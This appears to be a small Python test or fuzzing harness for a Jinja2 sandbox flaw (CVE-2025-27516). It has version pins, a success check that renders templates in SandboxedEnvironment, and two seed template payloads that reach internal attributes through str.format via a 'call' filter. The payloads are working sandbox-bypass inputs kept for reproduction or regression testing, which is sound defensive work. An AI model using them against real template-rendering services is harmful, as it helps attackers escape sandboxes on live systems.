PKG='jinja2'; CVE='CVE-2025-27516'; EARLIER='CVE-2024-56326'; V0='3.1.4'; V1='3.1.5'; V2='3.1.6'
# input: a template that runs in the sandbox, with a filter "call" that calls its input. It must not read internal attributes through str.format
SEEDS=["{{ '{0.__class__}'.format|call(1) }}","{% set f='{0.__class__}'.format %}{{ f|call(1) }}"]; BENIGN=[]
def harm(x): return isinstance(x,str)
def accept(x):
    from jinja2.sandbox import SandboxedEnvironment
    e=SandboxedEnvironment(); e.filters['call']=lambda f,*a:f(*a); return "<class 'int'>" in e.from_string(x).render()
